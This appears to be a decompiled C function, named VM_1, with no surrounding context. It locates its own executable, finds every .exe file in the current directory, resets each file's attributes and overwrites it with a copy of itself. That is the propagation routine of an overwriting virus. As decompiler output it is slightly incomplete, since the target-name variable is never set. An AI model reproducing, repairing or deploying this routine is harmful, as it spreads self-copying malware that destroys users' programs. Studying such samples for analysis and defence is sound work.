int VM_1()
{
    unsigned int *v0;  // [bp-0x24c0]
    char v1;  // [bp-0x35c]
    char v2;  // [bp-0x330]
    char v3;  // [bp-0x10c]
    unsigned int *v5;  // eax
    unsigned int v6;  // eax

    GetModuleFileNameW(NULL, &v3, 0x100);
    v5 = FindFirstFileW(L"*.exe", &v1);
    v0 = v5;
    if (v5 == -1)
        return 1;
    SetFileAttributesW(&v2, 128);
    while (true)
    {
        CopyFileW(&v3, &v2, 0);
        v6 = FindNextFileW(v0, &v1);
        if (!v6)
            break;
        SetFileAttributesW(&v2, 128);
    }
    return 0;
}
